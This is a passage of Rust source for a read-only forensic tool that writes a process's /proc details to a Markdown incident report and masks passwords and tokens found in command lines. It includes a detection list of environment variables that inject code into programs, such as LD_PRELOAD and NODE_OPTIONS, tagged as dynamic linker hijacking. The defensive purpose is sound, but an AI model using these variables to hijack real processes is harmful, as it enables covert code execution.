// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Everything about one process as a Markdown file, for an incident ticket or a case folder:
//! what it is and how it was started, the chain of processes above it and everything it started,
//! what it listens on and talks to, its privileges and isolation, what it has open and mapped,
//! the signs that it hides what it is, its executable's SHA-256 and package, and its raw /proc
//! files. It only reads.
//!
//! /proc is live: the file is what the process looked like when it was written. Reading another
//! user's exe link, environ, fd and maps needs root (a ptrace PTRACE_MODE_READ_FSCREDS check,
//! proc_pid_exe(5), proc_pid_environ(5)); without it those parts say they couldn't be read.

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fmt::Write as _;

use super::{cell, header, table};
use crate::distro::{Distro, Family};
use crate::security::Ctx;
use crate::sys::preload::Level;
use crate::sys::proc;
use crate::sys::proctree::{self, Sample};
use crate::sys::suspect::{base, takes_code, INTERPRETERS, SHELLS, STARTERS};
use crate::util::{fmt_bytes, fmt_local, sanitize};

/// Environment variables whose values the file keeps: what a responder reads to tell how the
/// process was started and whether its loading was tampered with. Every other variable is listed
/// by name only, because environments carry passwords and tokens under any name.
const ENV_SHOWN: &[&str] = &[
    "LD_PRELOAD", "LD_AUDIT", "LD_LIBRARY_PATH", "LD_BIND_NOW", "PATH", "PWD", "OLDPWD", "HOME", "USER", "LOGNAME", "SHELL", "TERM", "LANG",
    "SUDO_USER", "SUDO_UID", "SUDO_GID", "SUDO_COMMAND", "SSH_CONNECTION", "SSH_CLIENT", "SSH_TTY", "DISPLAY", "XDG_SESSION_ID", "INVOCATION_ID",
    "HISTFILE", "HISTSIZE", "HISTFILESIZE", "HISTCONTROL", "PROMPT_COMMAND", "BASH_ENV", "ENV", "PYTHONPATH", "PYTHONSTARTUP", "PYTHONHOME",
    "NODE_OPTIONS", "NODE_PATH", "PERL5LIB", "PERL5OPT", "RUBYOPT", "RUBYLIB", "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "http_proxy", "https_proxy",
    "HTTP_PROXY", "HTTPS_PROXY", "all_proxy", "ALL_PROXY", "no_proxy", "NO_PROXY", "container",
];

/// Variables that make a program load or run more code than its own, and why each matters.
const ENV_LOADS: &[(&str, &str)] = &[
    ("LD_PRELOAD", "libraries loaded into it before all others (ATT&CK T1574.006, Dynamic Linker Hijacking)"),
    ("LD_AUDIT", "libraries the dynamic linker loads to watch it (ld.so(8))"),
    ("LD_LIBRARY_PATH", "directories searched for libraries before the system ones (ld.so(8))"),
    ("BASH_ENV", "a file bash runs before a script (bash(1))"),
    ("PROMPT_COMMAND", "a command bash runs before every prompt (bash(1))"),
    ("PYTHONSTARTUP", "a file Python runs when it starts interactively"),
    ("NODE_OPTIONS", "options (such as --require) Node.js takes for every start"),
    ("PERL5OPT", "options (such as -M) Perl takes for every start"),
    ("RUBYOPT", "options (such as -r) Ruby takes for every start"),
    ("JAVA_TOOL_OPTIONS", "options (such as -javaagent) every JVM takes"),
];

/// A code block's text: sanitized, and unable to close the block early.
fn code(s: &str) -> String {
    sanitize(s).replace("```", "'''")
}

/// What stands in the file for a password or a token.
const LEFT_OUT: &str = "(left out)";

/// Whether an option or variable is named for a secret it holds: --password, --auth-token,
/// PGPASSWORD, DB_PASS, trustStorePassword; not --password-file, which names a file.
fn secret_name(name: &str) -> bool {
    let n = name.to_ascii_lowercase();
    let parts: Vec<&str> = n.split(['-', '_', '.', ':']).filter(|p| !p.is_empty()).collect();
    if parts.last().is_none_or(|l| ["file", "path", "fd", "stdin", "command", "env"].contains(l)) {
        return false;
    }
    // (not every name that ends in "pass": --bypass is none)
    let says = |p: &&str| matches!(*p, "pass" | "pwd" | "credentials" | "requirepass" | "masterauth" | "storepass" | "keypass") || ["password", "passwd", "passphrase", "secret", "token", "apikey"].iter().any(|s| p.ends_with(s));
    parts.iter().any(says) || parts.windows(2).any(|w| matches!(w, ["api" | "access" | "account", "key"]))
}

/// A name and nothing else, for telling "password: x" from "bob:password:x".
fn plain_name(name: &str) -> bool {
    !name.is_empty() && name.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))
}

/// The header whose value is a scheme and what goes with it.
fn is_authorization(name: &str) -> bool {
    name.eq_ignore_ascii_case("authorization") || name.eq_ignore_ascii_case("proxy-authorization")
}

/// What an option takes whose name doesn't say that it is a secret.
#[derive(Clone, Copy)]
enum Takes {
    /// A secret right behind it, without a space: mysql's -p alone asks for the password.
    Glued,
    /// A secret, right behind it or as the next word.
    Secret,
    /// A name, this character, and the password.
    Login(char),
}

/// Such options: the program (with a * the start of its name), the option, what it takes.
const SECRET_OPTIONS: [(&str, &str, Takes); 16] = [
    ("mysql*", "-p", Takes::Glued),
    ("mariadb*", "-p", Takes::Glued),
    ("sshpass", "-p", Takes::Secret),
    ("curl", "-u", Takes::Login(':')),
    ("curl", "--user", Takes::Login(':')),
    ("curl", "-U", Takes::Login(':')),
    ("curl", "--proxy-user", Takes::Login(':')),
    ("redis-cli", "-a", Takes::Secret),
    ("ldap*", "-w", Takes::Secret),
    ("smbclient", "-U", Takes::Login('%')),
    ("rpcclient", "-U", Takes::Login('%')),
    ("net", "-U", Takes::Login('%')),
    ("useradd", "-p", Takes::Secret),
    ("usermod", "-p", Takes::Secret),
    ("ssh-keygen", "-N", Takes::Secret),
    // docker login, podman login, az login
    ("login", "-p", Takes::Secret),
];
/// What sshpass starts, with a -p of its own that is a port.
const AFTER_SSHPASS: [&str; 4] = ["ssh", "scp", "sftp", "rsync"];
/// How a statement of SQL starts: after "mysql -e a; select b" the options are still mysql's.
const SQL: [&str; 12] = ["select", "insert", "update", "delete", "create", "alter", "drop", "grant", "flush", "show", "set", "use"];

/// What the program of a command does with its arguments, where that decides what a password in one is.
#[derive(Clone, Copy, Default, PartialEq)]
enum Role {
    #[default]
    Other,
    /// It hands them to a shell, which splits them once more.
    Runs,
    /// It writes them where a shell may read them, and a \n in them as the end of a line.
    Prints,
    /// NAME=value in front of the program it starts are variables.
    Sets,
    /// NAME=value after its -e, or git's -c, are settings.
    SetsWithE,
    /// Its -e, -c or -r takes code in another language than the shell's.
    Code,
    /// Its -e takes statements of SQL.
    Sql,
    /// A shell; and one with -c, which runs its argument.
    Shell,
    ShellWithC,
}

impl Role {
    fn of(name: &str) -> Role {
        match name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.') {
            "ssh" | "autossh" | "mosh" | "pssh" | "pdsh" | "clush" | "eval" | "watch" | "parallel" | "tmux" | "screen" | "trap" | "sg" => Role::Runs,
            "echo" | "printf" => Role::Prints,
            "env" | "sudo" | "export" | "declare" | "typeset" | "local" | "readonly" => Role::Sets,
            "docker" | "podman" | "nerdctl" | "ansible-playbook" | "git" => Role::SetsWithE,
            "mysql" | "mariadb" => Role::Sql,
            n if SHELLS.contains(&n) => Role::Shell,
            n if INTERPRETERS.contains(&n) => Role::Code,
            _ => Role::Other,
        }
    }
}

/// Who reads a text, as far as its quotes differ.
#[derive(Clone, Copy, Default, PartialEq)]
enum Language {
    /// A shell (POSIX.1-2024, Shell Command Language, 2.2): between ' and ' a backslash means nothing.
    #[default]
    Shell,
    /// bash, zsh or ksh: one that certainly has $'...' too.
    Bash,
    /// fish: there it escapes the next character.
    Fish,
    /// A database: so it does here, and $( ) means nothing.
    Sql,
    /// An interpreter's code: as with SQL. Only a string is a password in it, anything else is worked out.
    Code,
}

/// A text, and for each byte where it stands in the line that is masked: a text can be what the quotes of
/// another one hold, put together from pieces of it.
#[derive(Clone, Copy)]
struct Text<'a> {
    s: &'a str,
    at: &'a [(u32, u32)],
}

/// A word as the program gets it, without its quotes; or a part of one.
#[derive(Clone, Copy)]
struct Word<'a> {
    s: &'a str,
    at: &'a [(u32, u32)],
    /// For each byte which of `quotes` it stands in, from 1 on, and 0 for none; empty when there are none.
    within: &'a [u32],
    /// Where the quotes of the word stand in the line, from the first one to behind the second.
    quotes: &'a [(u32, u32)],
    /// Where the word stands in the line, with its quotes.
    from: u32,
    to: u32,
    /// What a command prints is glued to its end.
    open: bool,
}

impl<'a> Word<'a> {
    fn within(&self, i: usize) -> u32 {
        self.within.get(i).copied().unwrap_or(0)
    }

    /// Whether one pair of quotes holds all of it from `i` on.
    fn is_one(&self, i: usize) -> bool {
        let q = self.within(i);
        q != 0 && self.within[i..].iter().all(|w| *w == q)
    }

    fn part(&self, from: usize, to: usize) -> Word<'a> {
        let last = to == self.s.len();
        let quote = |i: usize, beside: usize| (self.within(i) != self.within(beside)).then(|| self.within(i)).filter(|q| *q != 0).map(|q| self.quotes[q as usize - 1]);
        let start = match from {
            0 => self.from,
            _ if from == self.s.len() => self.to,
            _ => quote(from, from - 1).map_or(self.at[from].0, |q| q.0),
        };
        let end = match to {
            _ if last => self.to,
            _ if to == from => start,
            _ => quote(to - 1, to).map_or(self.at[to - 1].1, |q| q.1),
        };
        Word { s: &self.s[from..to], at: &self.at[from..to], within: if self.within.is_empty() { &[] } else { &self.within[from..to] }, quotes: self.quotes, from: start, to: end, open: self.open && last }
    }

    /// Where a value in a list that starts at `from` ends: at the next , or & of the list itself, or at the end.
    /// And where that is.
    fn value_in_list(&self, from: usize, own: &dyn Fn(usize) -> bool) -> (usize, usize) {
        let after = (from..self.s.len()).find(|i| matches!(self.s.as_bytes()[*i], b',' | b'&') && own(*i)).unwrap_or(self.s.len());
        (self.inner(from, after, own), after)
    }

    /// Where a value ends that is followed by brackets and quotes up to `to`: those that close something around it
    /// aren't part of it.
    fn inner(&self, from: usize, to: usize, own: &dyn Fn(usize) -> bool) -> usize {
        let b = self.s.as_bytes();
        let mut end = to;
        while end > from && own(end - 1) && b")]}`\"',".contains(&b[end - 1]) {
            end -= 1;
        }
        // (a quote that it starts with, where quotes are characters like any other)
        end + usize::from(end > from && end < to && matches!(b[from], b'"' | b'\'') && b[from] == b[end])
    }
}

/// A word in quotes or with escapes: see [`Word`].
#[derive(Default)]
struct Quoted {
    s: String,
    at: Vec<(u32, u32)>,
    within: Vec<u32>,
    quotes: Vec<(u32, u32)>,
    /// What stands in $( ) and between two ` in it, which the shell runs before it is a word: only the marks
    /// around it are in `s`.
    commands: Vec<Quoted>,
}

impl Quoted {
    /// Add these bytes of a text, as they are.
    fn add(&mut self, t: Text, from: usize, to: usize, quote: u32) {
        self.s.push_str(&t.s[from..to]);
        self.at.extend(&t.at[from..to]);
        self.within.resize(self.s.len(), quote);
    }

    /// Add what these bytes stand for, a backslash and what it escapes.
    fn escaped(&mut self, t: Text, from: usize, to: usize, quote: u32, c: &str) {
        self.s.push_str(c);
        self.at.resize(self.s.len(), (t.at[from].0, t.at[to - 1].1));
        self.within.resize(self.s.len(), quote);
    }

    /// Add these bytes up to a command, and its marks.
    fn command(&mut self, t: Text, from: usize, start: usize, to: usize, quote: u32, its: Quoted) {
        self.add(t, from, start, quote);
        self.escaped(t, start, to, quote, if t.s.as_bytes()[start] == b'$' { "$()" } else { "``" });
        self.commands.push(its);
    }

    /// Add these bytes, and for each backslash and the byte behind it what they are to `means`, if that is
    /// something else.
    fn unescaped(&mut self, t: Text, from: usize, to: usize, quote: u32, means: fn(u8) -> Option<&'static str>) {
        let b = t.s.as_bytes();
        let (mut i, mut done) = (from, from);
        while i < to {
            if b[i] == b'\\' && i + 1 < to {
                if b[i + 1].is_ascii() && let Some(c) = means(b[i + 1]) {
                    self.add(t, done, i, quote);
                    self.escaped(t, i, i + 2, quote, c);
                    done = i + 2;
                }
                i += 1;
            }
            i += 1;
        }
        self.add(t, done, to, quote);
    }
}

/// What a backslash and this character are between two backticks, and between " and ".
fn in_backticks(c: u8) -> Option<&'static str> {
    if c == b'"' { None } else { in_double(c) }
}

fn in_double(c: u8) -> Option<&'static str> {
    Some(match c {
        b'\\' => "\\",
        b'`' => "`",
        b'$' => "$",
        b'"' => "\"",
        _ => return None,
    })
}

/// What they are in the strings of SQL and of the programs' languages.
fn in_string(c: u8) -> Option<&'static str> {
    Some(match c {
        b'\\' => "\\",
        b'\'' => "'",
        b'"' => "\"",
        _ => return None,
    })
}

/// What they are in $'...' and to printf and echo: a letter or a digit can be any character, the end of a line too.
fn printed(c: u8) -> Option<&'static str> {
    if c.is_ascii_alphanumeric() { Some("\n") } else { in_string(c) }
}

/// What a text is made of.
enum Token {
    /// A word: from where to where in the text, whether what a command prints is glued to it, and without its
    /// quotes, if it has any.
    Word(usize, usize, bool, Option<Box<Quoted>>),
    /// The command between two backticks.
    Command(Box<Quoted>),
    /// The end of a command, where another one may start: ; for all that ends one for good, | for a pipe, & for
    /// one between two words, as in an address, $ for the start of $( ), and ( and ).
    End(u8),
    /// < or > and the like: a file follows.
    Redirect,
}

impl Token {
    fn word<'a>(&'a self, t: Text<'a>) -> Option<Word<'a>> {
        let Token::Word(from, to, open, quoted) = self else { return None };
        // (an argument can be empty)
        let at = |i: usize| t.at.get(i).map_or(t.s.len() as u32, |a| a.0);
        let end = if from < to { t.at[*to - 1].1 } else { at(*from) };
        let w = Word { s: &t.s[*from..*to], at: &t.at[*from..*to], within: &[], quotes: &[], from: at(*from), to: end, open: *open };
        Some(quoted.as_ref().map_or(w, |q| Word { s: &q.s, at: &q.at, within: &q.within, quotes: &q.quotes, ..w }))
    }
}

/// The reading of a text, once and from its start to its end.
struct Reader<'a> {
    t: Text<'a>,
    b: &'a [u8],
    language: Language,
    /// Up to here a quote is a character like any other: it stands in a comment, or it can't be told for certain
    /// which quotes belong together. Then every blank and every backslash ends a word, so that nothing is taken for a
    /// part of a password.
    plain: usize,
    /// Whether a ', a " or a ` can still have a second one.
    second: [bool; 3],
    /// Where the last line starts, or may start.
    last_line: usize,
}

/// What stands for a control character ([`sanitize`]), and can have been the end of a line.
const REPLACED: &[u8] = "\u{FFFD}".as_bytes();

fn blank(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\r' | 0x0b | 0x0c)
}

/// The words of a text and what is between them. `plain`: its quotes are characters like any other.
fn read(t: Text, language: Language, plain: bool) -> Vec<Token> {
    let b = t.s.as_bytes();
    let mut r = Reader { t, b, language, plain: if plain { b.len() } else { 0 }, second: [true; 3], last_line: b.iter().rposition(|b| matches!(b, b'\n' | 0xef)).unwrap_or(0) };
    let (mut out, mut i) = (Vec::with_capacity(b.len() / 6 + 1), 0);
    while i < b.len() {
        if blank(b[i]) {
            i += 1;
            continue;
        }
        let (token, to) = r.mark(i).unwrap_or_else(|| r.word(i));
        out.push(token);
        i = to;
    }
    out
}

impl Reader<'_> {
    fn is(&self, i: usize, c: u8) -> bool {
        self.b.get(i) == Some(&c)
    }

    fn blank_at(&self, i: usize) -> bool {
        self.b.get(i).is_none_or(|b| blank(*b) || *b == b'\n')
    }

    /// Whether a word ends here.
    fn ends(&self, i: usize) -> bool {
        match self.b[i] {
            b';' | b'|' | b'&' | b'(' | b')' | b'<' | b'>' | b'\n' | b'`' => true,
            b'$' => self.is(i + 1, b'('),
            0xef => self.b[i..].starts_with(REPLACED),
            // (in a string with escapes it can stand for the end of a line)
            b'\\' => i < self.plain,
            b => blank(b),
        }
    }

    /// Whether what stands here within a word is a < or > of its own, as in "a" => "b" or password=a>b, which is no
    /// shell's: there the name of a file follows, and that has a path here.
    fn is_angle(&self, i: usize) -> bool {
        match self.b[i] {
            b'>' if self.is(i - 1, b'=') => true,
            b'<' | b'>' => self.b.get(i + 1).is_some_and(u8::is_ascii_alphanumeric),
            _ => false,
        }
    }

    /// What stands here between two words, and where it ends.
    fn mark(&mut self, i: usize) -> Option<(Token, usize)> {
        let end = |c: u8, n: usize| Some((Token::End(c), i + n));
        match self.b[i] {
            b'\n' | b';' => end(b';', 1),
            0xef if self.ends(i) => end(b';', REPLACED.len()),
            b'\\' if self.ends(i) => end(b'&', 1),
            c @ (b'(' | b')') => end(c, 1),
            b'$' if self.ends(i) => end(b'$', 2),
            b'|' if self.is(i + 1, b'|') => end(b';', 2),
            b'|' => end(b'|', 1 + usize::from(self.is(i + 1, b'&'))),
            b'&' if self.is(i + 1, b'&') => end(b';', 2),
            b'&' if self.is(i + 1, b'>') => Some((Token::Redirect, i + 2 + usize::from(self.is(i + 2, b'>')))),
            b'&' => end(if i == 0 || self.blank_at(i - 1) || self.blank_at(i + 1) { b';' } else { b'&' }, 1),
            b'<' | b'>' => {
                let n = self.b[i..].iter().take_while(|b| matches!(b, b'<' | b'>')).count();
                if n == 2 && self.is(i, b'<') && i >= self.plain {
                    // the text that follows a << has quotes that are none
                    self.plain = self.b.len();
                }
                Some((Token::Redirect, i + n + usize::from(self.is(i + n, b'&') || self.is(i + n, b'|'))))
            }
            b'`' => match self.backtick(i) {
                Some(to) => {
                    let mut q = Quoted::default();
                    q.unescaped(self.t, i + 1, to - 1, 0, in_backticks);
                    Some((Token::Command(Box::new(q)), to))
                }
                None => end(b';', 1),
            },
            _ => None,
        }
    }

    /// Where the command that starts with the backtick at `i` ends, behind the next one without a backslash.
    fn backtick(&mut self, i: usize) -> Option<usize> {
        if i < self.plain || !self.second[2] {
            return None;
        }
        let to = self.next(i + 1, b'`', true);
        self.second[2] = to.is_some();
        to
    }

    /// The place behind the next `c`; where `escapes`, not one with a backslash in front of it.
    fn next(&self, from: usize, c: u8, escapes: bool) -> Option<usize> {
        let mut i = from;
        while let Some(b) = self.b.get(i) {
            if *b == c {
                return Some(i + 1);
            }
            i += if escapes && *b == b'\\' { 2 } else { 1 };
        }
        None
    }

    /// The word that starts here, and where it ends.
    fn word(&mut self, from: usize) -> (Token, usize) {
        if self.is(from, b'#') && from >= self.plain && from < self.last_line {
            // a comment, up to the end of its line
            self.plain = self.b[from..].iter().position(|b| *b == b'\n').map_or(self.b.len(), |n| from + n);
        }
        let (mut i, mut done) = (from, from);
        let mut q: Option<Box<Quoted>> = None;
        while i < self.b.len() && (!self.ends(i) || i > from && self.is_angle(i)) {
            if matches!(self.b[i], b'\\' | b'\'' | b'"') && i >= self.plain {
                let word = q.get_or_insert_default();
                // (the $ of $'...' and $"..." belongs to the quotes)
                let dollar = self.b[i] != b'\\' && matches!(self.language, Language::Shell | Language::Bash) && self.dollar(done, i);
                let start = i - usize::from(dollar);
                word.add(self.t, done, start, 0);
                done = start;
                if let Some(to) = self.quotes(i, dollar, word) {
                    let at = &self.t.at;
                    word.quotes.push((at[start].0, at[to - 1].1));
                    (i, done) = (to, to);
                    continue;
                }
            }
            i += 1;
        }
        if let Some(word) = &mut q {
            word.add(self.t, done, i, 0);
        }
        let open = i < self.b.len() && matches!(self.b[i], b'$' | b'`');
        (Token::Word(from, i, open, q), i)
    }

    /// What stands in the quotes that open at `i`, or behind the backslash there, added to `word`, and where that
    /// ends. None where nothing ends it: then it is a character like any other. `dollar`: see [`Reader::single`].
    fn quotes(&mut self, i: usize, dollar: bool, word: &mut Quoted) -> Option<usize> {
        let id = word.quotes.len() as u32 + 1;
        match self.b[i] {
            b'\\' => {
                let c = self.t.s[i + 1..].chars().next()?;
                let to = i + 1 + c.len_utf8();
                // (behind it the end of a line is none)
                if !matches!(c, '\n' | '\u{FFFD}') {
                    word.escaped(self.t, i, to, id, &self.t.s[i + 1..to]);
                }
                Some(to)
            }
            b'\'' => {
                let end = if self.second[0] { self.single(i, dollar) } else { Ok(None) };
                if end.is_err() || dollar && end == Ok(None) {
                    self.plain = self.b.len();
                }
                self.second[0] &= end != Ok(None);
                let to = end.ok()??;
                match (self.language, dollar) {
                    // (to a plain sh it isn't escaped: what stands there may end a word)
                    (Language::Shell, true) => word.unescaped(self.t, i + 1, to - 1, id, |_| Some("\n")),
                    (Language::Bash, true) => word.unescaped(self.t, i + 1, to - 1, id, printed),
                    (Language::Shell | Language::Bash, false) => word.add(self.t, i + 1, to - 1, id),
                    _ => word.unescaped(self.t, i + 1, to - 1, id, in_string),
                }
                Some(to)
            }
            _ if matches!(self.language, Language::Sql | Language::Code) => {
                let to = if self.second[1] { self.next(i + 1, b'"', true) } else { None };
                self.second[1] &= to.is_some();
                word.unescaped(self.t, i + 1, to? - 1, id, in_string);
                to
            }
            _ => self.double(i, id, word),
        }
    }

    /// Where a ' that opens at `i` is closed. `dollar`: a $ stands before it, and in $'...' of bash a backslash does
    /// escape, where a plain sh has a $ and a string. Err: this may be either shell, and it makes a difference.
    fn single(&self, i: usize, dollar: bool) -> Result<Option<usize>, ()> {
        let to = self.next(i + 1, b'\'', dollar || !matches!(self.language, Language::Shell | Language::Bash));
        if dollar && self.language == Language::Shell && self.next(i + 1, b'\'', false) != to { Err(()) } else { Ok(to) }
    }

    /// Whether the character in front of `i` is a $ that says something about the next one ($$ is a number).
    fn dollar(&self, from: usize, i: usize) -> bool {
        self.b[from..i].iter().rev().take_while(|b| **b == b'$').count() % 2 == 1
    }

    /// [`Reader::quotes`] for the " of a shell: the commands within it have quotes of their own.
    fn double(&mut self, i: usize, id: u32, word: &mut Quoted) -> Option<usize> {
        if !self.second[1] {
            return None;
        }
        let was = (word.s.len(), word.commands.len());
        // the brackets and quotes open within it, the innermost last; where the command starts that it is in
        let (mut open, mut command): (Vec<u8>, _) = (Vec::new(), None);
        // up to where it is added to the word; behind the last thing that isn't a character of its own
        let (mut j, mut done, mut last) = (i + 1, i + 1, i + 1);
        let end = loop {
            let Some(&c) = self.b.get(j) else { break Ok(None) };
            let within = open.last().copied().unwrap_or(b'"');
            let from = j;
            j += match (within, c) {
                (_, b'\\') => {
                    if open.is_empty() && let Some(c) = self.b.get(j + 1).and_then(|c| in_double(*c)) {
                        word.add(self.t, done, j, id);
                        word.escaped(self.t, j, j + 2, id, c);
                        done = j + 2;
                    }
                    2
                }
                (b'"', b'"') if open.is_empty() => {
                    word.add(self.t, done, j, id);
                    break Ok(Some(j + 1));
                }
                (b'"', b'"') | (b'(', b')') | (b'{', b'}') => {
                    open.pop();
                    if let Some((from, _)) = command.filter(|(_, d)| *d == open.len()) {
                        let mut its = Quoted::default();
                        its.add(self.t, from + 2, j, 0);
                        word.command(self.t, done, from, j + 1, id, its);
                        (command, done) = (None, j + 1);
                    }
                    1
                }
                (_, b'"') | (b'(', b'(') => {
                    open.push(c);
                    1
                }
                (_, b'$') if self.is(j + 1, b'(') || self.is(j + 1, b'{') => {
                    if self.is(j + 1, b'(') && command.is_none() {
                        command = Some((j, open.len()));
                    }
                    open.push(self.b[j + 1]);
                    2
                }
                (_, b'`') => {
                    let Some(to) = self.next(j + 1, b'`', true) else { break Ok(None) };
                    if command.is_none() {
                        let mut its = Quoted::default();
                        its.unescaped(self.t, j + 1, to - 1, 0, in_double);
                        word.command(self.t, done, j, to, id, its);
                        done = to;
                    }
                    to - j
                }
                (b'(', b'\'') => match self.single(j, self.dollar(last, j)) {
                    Ok(Some(to)) => to - j,
                    Ok(None) => break Ok(None),
                    Err(()) => break Err(()),
                },
                // where a pattern, a comment or the text behind a << stands, brackets and quotes can be none
                (b'{', b'\'') | (b'(', b'#' | b'<' | b'c') if self.in_doubt(j) => break Err(()),
                _ => 1,
            };
            if j > from + 1 {
                last = j;
            }
        };
        match end {
            Ok(Some(to)) => return Some(to),
            // no other one is closed either
            Ok(None) => self.second[1] = false,
            Err(()) => self.plain = self.b.len(),
        }
        word.s.truncate(was.0);
        word.at.truncate(was.0);
        word.within.truncate(was.0);
        word.commands.truncate(was.1);
        None
    }

    /// Whether what stands here, in a command within quotes, makes it uncertain where those end.
    fn in_doubt(&self, j: usize) -> bool {
        let starts = self.blank_at(j - 1) || b"(;|&`".contains(&self.b[j - 1]);
        match self.b[j] {
            b'#' => starts,
            b'<' => self.is(j + 1, b'<') && !self.is(j + 2, b'<') && !self.is(j - 1, b'<'),
            b'c' => starts && self.b[j..].starts_with(b"case") && self.blank_at(j + 4),
            _ => true,
        }
    }
}

/// How long the name, the number or the like at the start of `s` is: to a space, a quote, a bracket, or what
/// separates commands and the parts of a list or an address; with the = after a name.
fn token(s: &str) -> usize {
    let ends = |b: &u8| matches!(b, b'=' | b' ' | b'\t'..=b'\r' | b';' | b'|' | b'(' | b')' | b'`' | b'\'' | b'"' | b'{' | b'}' | b'[' | b']' | b'<' | b'>' | b',' | b'?' | b'&');
    s.bytes().position(|b| ends(&b)).map_or(s.len(), |i| i + usize::from(s.as_bytes()[i] == b'='))
}

/// How long the mark between a name and its value is that `s` starts with, as in "name": "value".
fn joins(s: &str) -> Option<usize> {
    [":", "=>", "="].iter().find(|m| s.starts_with(**m)).map(|m| m.len()).filter(|_| !s.starts_with("=="))
}

/// Where a shell would split this, or run some of it, if it got to read it.
fn split(s: &str) -> Option<usize> {
    s.bytes().position(|b| blank(b) || matches!(b, b'\n' | b';' | b'|' | b'&' | b'(' | b')' | b'<' | b'>' | b'`' | b'\'' | b'"' | b'\\' | 0xef))
}

/// Whether what follows this option or setting is a command, or code: sh -c, perl -e, --rsh, ProxyCommand=.
fn runs(option: &str) -> bool {
    let o = option.to_ascii_lowercase();
    // (among others too: bash -lc, perl -we)
    let short = option.starts_with('-') && !option.starts_with("--") && option.len() < 6;
    short && (option.contains(['c', 'e', 'E']) || matches!(option, "-r" | "-S" | "-x")) || ["command", "cmd", "exec", "eval", "shell", "rsh", "script", "program", "hook"].iter().any(|w| o.contains(w))
}

/// Whether some of this is done by whoever reads it, and so worth seeing: the value is none that is left out.
fn does(s: &str) -> bool {
    s.contains("$(") || s.contains('`')
}

/// Whether a string in code could be code itself, where its quotes were taken the wrong way round: it starts a
/// program, or goes on with a call. (A password can have a ; or a bracket in it.)
fn like_code(s: &str) -> bool {
    let call = |s: &str| {
        let s = s.trim_start();
        let name = s.find(|c: char| !c.is_ascii_alphanumeric() && !matches!(c, '_' | '.' | ':' | '$')).unwrap_or(s.len());
        name > 0 && s[name..].trim_start().starts_with('(')
    };
    s.contains("%x") || s.split(|c: char| !c.is_ascii_alphanumeric()).any(|w| matches!(w, "qx" | "system" | "exec")) || s.split([';', '\n']).skip(1).any(call)
}

/// What only passes a password on in another form, so that the string in it is the password.
const WRAPS: &[&str] = &["hashSync", "str", "String", "bytes", "bytearray", "SecretStr", "bcrypt", "make_password", "hash_password", "password_hash", "quote", "quote_plus"];

/// Whether a function is one of those, whatever it belongs to: urllib.parse.quote_plus, \Hash::make.
fn wraps(call: &str) -> bool {
    WRAPS.contains(&call.rsplit(['.', ':', '\\']).next().unwrap_or(call)) || call.ends_with("Hash::make")
}

/// Whether it can be the name of a function: Hash::make, \Str::random, $this->run.
fn plain_call(w: &str) -> bool {
    let w = w.replace("->", ".");
    w.starts_with(|c: char| c.is_ascii_alphabetic() || matches!(c, '\\' | '_' | '$')) && w.bytes().all(|b| b.is_ascii_alphanumeric() || b"_:.\\$".contains(&b))
}

/// A word such as password=>\Hash::make in what stands up to its = or >, and the function with its class.
fn split_class(w: &str) -> (&str, &str) {
    w.split_at(w.rfind(['=', '>']).map_or(0, |i| i + 1))
}

/// How long the letters are that Python has in front of a string's quotes, as in b"x", if some are at `from`.
fn prefix(w: &Word, from: usize) -> usize {
    let n = w.s[from..].bytes().take(2).take_while(|b| b"bBrRfFuU".contains(b)).count();
    if n > 0 && from + n < w.s.len() && (from..from + n).all(|i| w.within(i) == 0) && w.within(from + n) != 0 { n } else { 0 }
}

/// Whether the value that starts at `v` of the word, behind this name and a =, is a secret. (PWD=/srv is a
/// directory, and $password=... is code, in which only a string is one.)
fn holds_secret(name: &str, w: &Word, v: usize) -> bool {
    secret_name(name) && !(name.eq_ignore_ascii_case("pwd") && w.s[v..].starts_with('/')) && (!name.starts_with(['$', '@']) || w.within(v) != 0 || w.s[v..].starts_with(['\'', '"']))
}

/// How a value of an Authorization header starts, with the token as the next word.
fn is_scheme(s: &str) -> bool {
    ["bearer", "basic", "digest", "token"].iter().any(|k| s.eq_ignore_ascii_case(k))
}

/// What the next word is.
#[derive(Clone, Copy, Default, PartialEq)]
enum Next {
    #[default]
    Plain,
    /// A password or a token.
    Secret,
    /// A name, this character, and a password.
    Login(char),
    /// The value of an Authorization header: a scheme and what goes with it; where the scheme stands, if it
    /// was the word before.
    Header(Option<u32>),
    /// The value of a name in quotes, as in JSON: up to the end of its quotes, or to the next comma.
    Listed,
}

/// What is known of the command that a word belongs to.
#[derive(Clone, Copy, Default)]
struct Command {
    /// Which of [`SECRET_OPTIONS`] the program named last has, one bit for each.
    options: u32,
    role: Role,
    next: Next,
    /// It is a statement of SQL about an account: what comes after BY and PASSWORD is a password.
    account: bool,
}

/// How much of a line is read at once: anybody can write a message of many megabytes into the journal, and the words
/// of one take more room than the line. What a history gives and a process's arguments are shorter than this.
const PART: usize = 256 << 10;

/// How many quotes within quotes are read as such: deeper ones are characters like any other.
const DEPTH: usize = 8;

/// A walk over a command line, or any line, that finds the secrets in it: each word is read once for each pair of
/// quotes around it, and nothing is looked at again from another place, so that the time goes with the length. What
/// a shell or an interpreter would run is never part of a secret: where that isn't certain, it is shown.
#[derive(Default)]
struct Mask {
    /// What is shown for which part of the line.
    cuts: Vec<(u32, u32, &'static str)>,
    now: Command,
    language: Language,
    /// It can't be told for certain which quotes are some: a value ends where one without quotes does.
    doubt: bool,
}

impl Mask {
    /// The line without what was found in it.
    fn shown(&mut self, line: &str) -> String {
        self.cuts.sort_unstable_by_key(|c| c.0);
        let (mut out, mut at) = (String::with_capacity(line.len()), 0);
        for (from, to, text) in &self.cuts {
            out.push_str(&line[at..(*from as usize).max(at)]);
            out.push_str(text);
            at = at.max(*to as usize);
        }
        out + &line[at..]
    }

    /// The secrets of a line that can be long, part by part. `at`: where its bytes stand in what is shown.
    fn parts(&mut self, line: &str, at: &[(u32, u32)], language: Language) {
        let mut from = 0;
        while from < line.len() {
            // up to the last blank of a part, or at least up to a character's end
            let most = (from + PART..line.len()).find(|i| line.is_char_boundary(*i)).unwrap_or(line.len());
            let to = if most == line.len() { most } else { line[from..most].rfind(' ').map_or(most, |i| from + i + 1) };
            // (which quotes are open behind the first part isn't known)
